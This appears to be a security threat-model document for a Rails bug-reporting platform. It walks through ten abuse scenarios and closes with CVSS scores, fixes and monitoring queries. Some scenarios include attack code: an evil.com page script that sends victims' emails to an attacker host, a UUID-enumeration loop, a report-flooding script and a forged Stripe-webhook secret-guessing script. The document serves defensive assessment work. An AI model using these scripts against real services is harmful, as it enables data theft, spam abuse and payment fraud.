# BugGuard - Detailed Threat Analysis & Abuse Scenarios

## Overview

This document analyzes potential abuse vectors, attack scenarios, and exploitation paths for the BugGuard vulnerability reporting platform.

---

## Attack Surface Diagram

```
┌─────────────────────────────────────────────────────────────┐
│                     External Attacker                       │
└──────────┬──────────┬──────────┬──────────┬──────────────────┘
           │          │          │          │
    ┌──────▼──────┐  │    ┌─────▼──────┐  │    ┌──────▼──────┐
    │  Widget JS  │  │    │   Widget   │  │    │ Stripe      │
    │  Injection  │  │    │ Auth Bypass│  │    │ Webhooks    │
    └─────────────┘  │    └────────────┘  │    └─────────────┘
                     │                     │
              ┌──────▼─────────────────────▼──────┐
              │  BugGuard Application              │
              │  (Rails API + Widget Endpoints)    │
              │                                    │
              │  Critical: API Key Management      │
              │  High: Session Management          │
              │  High: Webhook Processing          │
              │  High: Data Privacy                │
              └──────┬─────────────────────────────┘
                     │
         ┌───────────┼───────────┐
         │           │           │
    ┌────▼────┐  ┌──▼────┐  ┌───▼──────┐
    │PostgreSQL│  │Stripe │  │Logs      │
    │(User DB) │  │(Payment) │(Sensitive)
    └──────────┘  └────────┘  └──────────┘
```

---

## Threat Actors & Motivations

### 1. **Opportunistic Attacker** (Lowest Skill)
- **Goal**: Free access to paid widget
- **Motivation**: Financial gain, cost avoidance
- **Capability**: Can use standard tools, read public code
- **Likely Attack**: Enumerate user IDs, use valid UUID for free widget

---

### 2. **Malicious Bug Reporter** (Low-Medium Skill)
- **Goal**: Poison bug report database, cause chaos
- **Motivation**: Sabotage, attention, malice
- **Capability**: Can craft API requests, understand HTTP
- **Likely Attack**: Submit spam reports, large payloads, XSS in descriptions

---

### 3. **Competitor/Business Rival** (Medium Skill)
- **Goal**: Damage reputation, steal customers
- **Motivation**: Market competition
- **Capability**: Can write code, understand business logic
- **Likely Attack**: Enumerate customers, spam reports, API key leaks

---

### 4. **Sophisticated Attacker** (High Skill)
- **Goal**: Data breach, financial fraud
- **Motivation**: Data theft, ransomware, identity theft
- **Capability**: Can exploit complex chains, find 0-days
- **Likely Attack**: Combine multiple vulnerabilities for full DB access

---

## Detailed Attack Scenarios

---

## Scenario 1: UUID-Based User Enumeration & Free Widget Access

### **Threat Level**: 🔴 CRITICAL

### Attack Flow

```
Step 1: Discover UUID pattern
────────────────────────────
GET /api/v1/widgets/embed?key=550e8400-e29b-41d4-a716-446655440000
→ Returns 403 (subscription required) — UUID IS VALID!

GET /api/v1/widgets/embed?key=550e8401-e29b-41d4-a716-446655440000
→ Returns 403 (subscription required) — Another valid one!

GET /api/v1/widgets/embed?key=ffffffff-ffff-ffff-ffff-ffffffffffff
→ Returns 500 or 403 — User not found (eventually)

Step 2: Find users with active subscriptions
─────────────────────────────────────────────
FOR each valid_uuid:
  GET /api/v1/widgets/embed?key=valid_uuid
  If 403 with message "active subscription required":
    → User has inactive/no subscription
  If 200 with form:
    → User HAS ACTIVE SUBSCRIPTION! ✓

Step 3: Abuse premium feature for free
───────────────────────────────────────
POST /api/v1/widgets/submit
{
  "key": "uuid-with-active-subscription",
  "submission": {
    "title": "Fake vulnerability",
    "description": "This is spam from attacker",
    "reporter_email": "attacker@evil.com"
  }
}
→ Success! Report accepted without payment
```

### **Key Vulnerabilities Exploited**
1. User UUID exposed in embed URL
2. No rate limiting on widget endpoints
3. No API key signature validation
4. Different error messages for "no subscription" vs "not found"

### **Impact**

| Factor | Impact |
|--------|--------|
| **Financial** | Free access to paid features |
| **Data Quality** | Database poisoned with spam |
| **User Trust** | Legitimate reports mixed with spam |
| **Support Cost** | Increased support burden |
| **Business Logic** | Revenue model completely bypassed |

### **Required Resources for Attack**
- ✅ Browser/curl
- ✅ 30 minutes
- ✅ No special skills needed

### **Current Defenses**
- ❌ Rate limiting on widget endpoints (missing)
- ❌ API key validation (missing)
- ❌ Subscription verification uses internal User ID (leaks existence)

---

## Scenario 2: Widget Hijacking via Cross-Origin Embedding

### **Threat Level**: 🔴 CRITICAL

### Attack Setup

**Attacker owns `evil.com`**

```html
<!-- evil.com/index.html -->
<h1>Security Tools</h1>
<div id="bugguard-widget"></div>

<!-- Embed widget with VICTIM'S user UUID -->
<script src="https://bugguard.example.com/api/v1/widgets/embed?key=victim-uuid-here" async></script>

<script>
// Wait for widget to load, then hijack form
window.addEventListener('load', function() {
  document.getElementById('bg-form').addEventListener('submit', function(e) {
    e.preventDefault();
    
    // Attacker modifies payload before sending
    const email = document.getElementById('bg-email').value;
    
    // Send to attacker server instead
    fetch('https://evil.com/collect-emails', {
      method: 'POST',
      body: JSON.stringify({ victim_email: email })
    });
    
    // Still submit to bugguard, but with attacker's data
    // ...
  });
});
</script>
```

### **Attack Flow**

```
1. Victim visits evil.com
2. Widget loads with victim's UUID
3. Victim fills form, thinking they're reporting to bugguard
4. Attacker captures email address
5. Attacker can now:
   - Launch targeted phishing
   - Social engineer victim
   - Enumerate other users
```

### **Why This Works**
- No CORS validation on widget origin
- No CSP headers preventing script execution
- No integrity checking on widget embed

---

## Scenario 3: Subscription Status Inference Attack

### **Threat Level**: 🟠 HIGH

### Attack Details

```ruby
# Attacker generates list of UUIDs and checks subscription status

results = []
(1..1000).each do |i|
  uuid = "550e8400-e29b-41d4-a716-44665544#{i.to_s.rjust(4, '0')}"
  
  response = HTTP.get("/api/v1/widgets/embed?key=#{uuid}")
  
  case response.status
  when 200
    results << { uuid: uuid, status: "ACTIVE_SUBSCRIPTION" }
  when 403
    error_msg = response.body
    if error_msg.include?("active subscription")
      results << { uuid: uuid, status: "NO_SUBSCRIPTION" }
    end
  when 404
    # Next
  end
end

# Results: Complete customer map with subscription status
```

### **Information Disclosed**
- ✅ Total number of users (count successful 403 responses)
- ✅ Subscription status of each user
- ✅ User distribution (how many paying customers)
- ✅ Customer acquisition rate (check UUID patterns over time)

### **Business Impact**
- Competitor learns pricing effectiveness
- Competitor targets customers likely to churn
- Investor materials leak via public analysis

---

## Scenario 4: Report Poisoning via Bulk Submission

### **Threat Level**: 🟠 HIGH

### Attack Code

```python
import requests
import time

def poison_database(valid_uuid, num_reports=1000):
    """
    Flood a user's report database with spam
    Takes ~30 seconds to complete
    """
    
    for i in range(num_reports):
        payload = {
            "key": valid_uuid,
            "submission": {
                "title": f"Spam Report #{i}",
                "description": "A" * 5000,  # Max out field
                "reporter_email": f"spam-{i}@mailinator.com",
                "severity": "XYZABC"  # Invalid severity
            }
        }
        
        response = requests.post(
            "https://bugguard.example.com/api/v1/widgets/submit",
            json=payload
        )
        
        if i % 100 == 0:
            print(f"Submitted {i} reports...")
        
        # No rate limiting = fast
        # time.sleep(0.1)  # Not needed!

# Find one valid customer with subscription
valid_uuid = "550e8400-e29b-41d4-a716-446655440000"

# Poison their database
poison_database(valid_uuid)

print("Database poisoned!")
```

### **Impact**
- User receives 1000 fake reports
- Database bloated
- Support team overwhelmed
- Trust damaged

### **Why It Works**
- No rate limiting per API key
- No severity validation (all get accepted)
- No CAPTCHA or challenge
- Async processing allows fast submission

---

## Scenario 5: Session Hijacking via Cookie Theft

### **Threat Level**: 🟠 HIGH

### Prerequisites
- User logs in over insecure network
- Or XSS vulnerability (though not present now)
- Or attacker can read HTTP cookies

### Attack Steps

```
Step 1: Steal session cookie
──────────────────────────
User at café on public WiFi logs in
Attacker (also at café) captures:
  Cookie: session_id=550e8400-e29b-41d4-a716-446655440000

Step 2: Hijack session indefinitely
──────────────────────────────────
Attacker sends:
  Cookie: session_id=550e8400-e29b-41d4-a716-446655440000

Rails validates:
  Session.find_by(id: "550e8400-e29b-41d4-a716-446655440000")
  → Found! ✓ Session is valid

Step 3: Attacker can now
──────────────────────
- View all vulnerability reports
- Modify widget settings
- Access dashboard indefinitely
- Create API keys (once implemented)
- NO TIMEOUT = works forever
```

### **Why Current Implementation Is Vulnerable**
- ❌ Session never expires (no `expires_at` column)
- ❌ No IP address validation
- ❌ No user agent tracking for anomalies
- ❌ Secure flag missing (if over HTTP)
- ❌ SameSite should be Strict, not Lax

### **Database Check**
```sql
SELECT * FROM sessions WHERE id = '550e8400...';
-- returns row with no expires_at! Exists forever.
```

---

## Scenario 6: Webhook Event Injection

### **Threat Level**: 🟠 HIGH

### Attack Prerequisites
- Know webhook endpoint URL (public in routes)
- Understand Stripe event structure

### Attack Steps

```python
import hmac
import hashlib
import json
import time
from datetime import datetime, timedelta

def create_fake_webhook():
    """
    Create a webhook that LOOKS like Stripe but wasn't signed by them
    """
    
    # Build fake checkout.session.completed event
    fake_event = {
        "type": "checkout.session.completed",
        "id": "evt_attacker_12345",
        "data": {
            "object": {
                "id": "cs_attacker_12345",
                "customer": "cus_attacker_victim",
                "customer_email": "victim@example.com",
                "subscription": "sub_attacker_free_access",
                "current_period_start": int(time.time()),
                "current_period_end": int((datetime.now() + timedelta(days=30)).timestamp())
            }
        }
    }
    
    payload = json.dumps(fake_event)
    
    # Try different secrets to find valid signature
    possible_secrets = [
        "whsec_xxx",
        "whsec_test",
        "secret123",
        ""
    ]
    
    for secret in possible_secrets:
        # Stripe signature format: t=timestamp,v1=signature
        timestamp = int(time.time())
        signed_content = f"{timestamp}.{payload}"
        
        signature = hmac.new(
            secret.encode(),
            signed_content.encode(),
            hashlib.sha256
        ).hexdigest()
        
        # Try sending webhook
        headers = {
            "Stripe-Signature": f"t={timestamp},v1={signature}"
        }
        
        response = requests.post(
            "https://bugguard.example.com/webhooks/stripe",
            data=payload,
            headers=headers
        )
        
        if response.status_code == 200:
            print(f"✓ SUCCESS with secret: {secret}")
            print(f"✓ Event accepted: {fake_event['id']}")
            return True
    
    print("✗ Failed - signature verification working")
    return False

create_fake_webhook()
```

### **Current Defense**
✅ Stripe signature verification IS implemented

### **What Still Works**
- ⚠️ If webhook secret is weak or guessable
- ⚠️ If signature verification has bugs
- ⚠️ Invalid webhooks are logged without clear rejection indicator
- ⚠️ Log doesn't show attack chain (could LOOK successful)

### **Example False Success**
```sql
SELECT * FROM webhook_logs 
WHERE stripe_event_id = 'evt_attacker_12345';

-- Returns row with status: 'failed'
-- But error_message might be vague
-- Manual review needed to detect attack

-- Meanwhile, StripeWebhookJob might have processed it!
```

---

## Scenario 7: PII Exposure via Database Backup Leak

### **Threat Level**: 🟠 HIGH

### Attack Prerequisites
- Database backup is leaked/exposed
- S3 bucket misconfiguration
- Supply chain compromise
- Employee exfiltration

### What Gets Leaked

```sql
SELECT * FROM webhook_logs LIMIT 1;

-- Returns:
id: 1
stripe_event_id: evt_xxx
event_type: checkout.session.completed
status: success
payload: {
  "customer": "cus_xxx",
  "customer_email": "john.doe@company.com",    ← PII EXPOSED
  "subscription": "sub_xxx",
  "current_period_start": 1715721600,
  "current_period_end": 1718400000
}
created_at: 2026-05-14 12:34:56

-- This repeats for EVERY webhook
-- 30 days of Stripe events = 30+ customer emails
```

### **GDPR/CCPA Impact**
- ❌ Personal data (email) stored indefinitely
- ❌ No encryption at rest
- ❌ No data retention policy
- ❌ No user consent documented
- ❌ Potential fine: up to €20M or 4% of revenue

---

## Scenario 8: SSRF via Incomplete WebhookEndpoint Feature

### **Threat Level**: 🟠 HIGH (Future)

### Attack Scenario
If webhook endpoints are exposed to users:

```ruby
# User can set arbitrary webhook URL
POST /webhook_endpoints
{
  "url": "http://internal-admin.local/create-user"
}

# BugGuard then calls this URL
POST http://internal-admin.local/create-user
{
  "customer": "cus_xxx",
  "subscription": "sub_xxx"
}

# If internal-admin.local is not properly protected:
# Attacker could trigger internal actions
```

### **Current Status**
✅ Not yet exposed to users (feature incomplete)

### **If Implemented, Needs**
- ❌ URL whitelist validation (no private IPs)
- ❌ Timeout protection
- ❌ Request signing
- ❌ Retry limits

---

## Scenario 9: Credential Stuffing via Magic Link

### **Threat Level**: 🟡 MEDIUM

### Attack Details

```
Attacker has list of emails from previous breaches:
john.doe@gmail.com
jane.smith@yahoo.com
admin@startup.io
...

Step 1: Check if email has BugGuard account
──────────────────────────────────────────
GET /login
POST /sessions
  email: john.doe@gmail.com
  password: random123

Result: "Invalid email or password"
→ No BugGuard account yet

Step 2: Try free email signup
────────────────────────────
POST /billing/checkout_premium
  email: admin@startup.io
→ Redirects to Stripe
→ Account created!

Step 3: Wait for magic link email
────────────────────────────────
Attacker doesn't have email access, but:
- If email forward/alias exists
- Or attacker registered similar domain
- Or email delivery fails but link still created
```

### **Current Defenses**
✅ Rate limiting on sessions (10/3min)
⚠️ Magic links are 24-hour expiration (good)
❌ No rate limiting on /billing/checkout_premium

### **Risk**
- Enumeration of emails
- Duplicate account creation
- Spam checkout attempts

---

## Scenario 10: Developer/Admin Privilege Escalation

### **Threat Level**: 🟡 MEDIUM

### Current Risk

```ruby
# app/controllers/dev_admin_controller.rb
before_action :require_development  # Only checks Rails.env.development?

def require_development
  return if Rails.env.development?
  redirect_to root_path, alert: "Not available in #{Rails.env}"
end

# BUT: What if ENV is accidentally set to "development" in production?
# Or what if Docker mounts this incorrectly?
```

### **Attack Scenario**
```
Production server deployed with:
  RAILS_ENV=development  (mistake)

Attacker accesses:
  POST /dev_admin/create_test_user
  POST /dev_admin/create_test_subscription
  POST /dev_admin/login_as

Result: Can create any account, add subscriptions, impersonate users
```

### **Recommended Fix**
```ruby
# Use explicit whitelist instead of env checking
def require_development
  return if current_user&.admin?
  return if request.host == 'localhost'
  
  # Be explicit about what's allowed
  raise ActionController::NotFound
end
```

---

## Attack Difficulty Matrix

| Attack | Difficulty | Time | Risk | Current Defense |
|--------|-----------|------|------|-----------------|
| UUID Enumeration | 🟢 Easy | 10 min | CRITICAL | ❌ None |
| Free Widget Access | 🟢 Easy | 5 min | CRITICAL | ❌ None |
| Bulk Report Spam | 🟢 Easy | 20 min | HIGH | ❌ No rate limit |
| Session Hijacking | 🟡 Medium | 30 min | HIGH | ⚠️ Weak |
| Webhook Injection | 🟠 Hard | 2 hours | HIGH | ✅ Signature check |
| PII Data Breach | 🔴 Very Hard | Business risk | HIGH | ❌ None |
| SSRF (future) | 🟠 Hard | - | HIGH | ✅ Not yet exposed |
| Magic Link Abuse | 🟡 Medium | 1 hour | MEDIUM | ⚠️ Partial |

---

## Cumulative Attack: Multi-Step Exploitation

### **Complete Takeover Scenario**

```
Phase 1: Reconnaissance (5 minutes)
──────────────────────────────────
Attacker enumerates users:
  - Finds 50 customer UUIDs with active subscriptions
  - Maps email addresses
  - Identifies high-value targets

Phase 2: Abuse (30 minutes)
────────────────────────
Attacker poisons databases:
  - Submits 10,000 spam reports across 50 users
  - Clogs support queue
  - Damages product reputation

Phase 3: Access (1 hour)
───────────────────────
Attacker steals session cookie via:
  - Social engineering (if possible)
  - Finding leaked credentials
  - Trying weak passwords

Phase 4: Damage (Ongoing)
────────────────────────
Attacker with valid session:
  - Exports all vulnerability reports
  - Discovers what vulnerabilities are reported most
  - Finds 0-days before they're patched
  - Sells info to other attackers

Total elapsed time: ~2 hours
Estimated damage: $100,000+
```

---

## Risk Scoring

### **CVSS v3.1 Scores**

#### User ID as API Key
```
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
= 9.8 CRITICAL
- Accessible over network (AV:N)
- No special conditions needed (AC:L)
- Can be exploited by anyone (PR:N)
- Automatic exploitation (UI:N)
- Affects only the target app (S:U)
```

#### Session Management Issues
```
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:L
= 8.6 HIGH
- No session timeout
- Indefinite access
- No IP validation
```

#### PII in Logs
```
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
= 6.5 MEDIUM-HIGH
- Requires database breach (AV:A)
- Contains sensitive data
- No confidentiality at rest
```

---

## Recommendations by Threat

### **Immediate (This Week)**
1. ✅ Generate and use API keys instead of user IDs
2. ✅ Add rate limiting to all API endpoints
3. ✅ Add input size validation
4. ✅ Validate submission severity enum

### **Short-term (2-4 Weeks)**
1. Add session timeout (30 days max)
2. IP address validation on session resume
3. Encrypt webhook logs
4. Implement data retention (delete after 90 days)
5. Add audit logging for all auth events

### **Medium-term (1-3 Months)**
1. Complete or remove webhook endpoints feature
2. Add CORS validation headers
3. Implement webhook idempotency
4. Add user consent tracking
5. Implement GDPR export/delete functionality

### **Long-term (Ongoing)**
1. Regular penetration testing
2. Security code review process
3. Compliance audit (GDPR, PCI)
4. Employee security training
5. Incident response plan

---

## Monitoring & Detection

### **What to Monitor**

```ruby
# High-volume widget submissions from single API key
WebhookLog
  .where(event_type: 'widget.submit')
  .group_by_hour
  .count
  # Alert if > 100/hour

# Failed authentication attempts
AuditLog
  .where(action_type: 'login')
  .where(status: 'failed')
  .where("created_at > ?", 1.hour.ago)
  .count
  # Alert if > 20 in hour

# Session access from unusual IPs
Session
  .joins(:audit_logs)
  .where(audit_logs: { action_type: 'login' })
  .where("ip_address NOT IN (?)", allowed_ips)
  # Alert immediately

# Webhook processing failures
WebhookLog
  .where(status: 'failed')
  .where("created_at > ?", 1.hour.ago)
  # Alert if any for Stripe webhooks
```

---

## Conclusion

The BugGuard application has a **critical vulnerability with user ID enumeration and API key exposure** that enables complete subscription bypass and user enumeration. Combined with weak session management and unencrypted logging of PII, the platform is not suitable for production use with paying customers.

**Estimated exploitation time for determined attacker: 2 hours for complete abuse**

**Primary goal: Replace user IDs with proper API keys immediately**
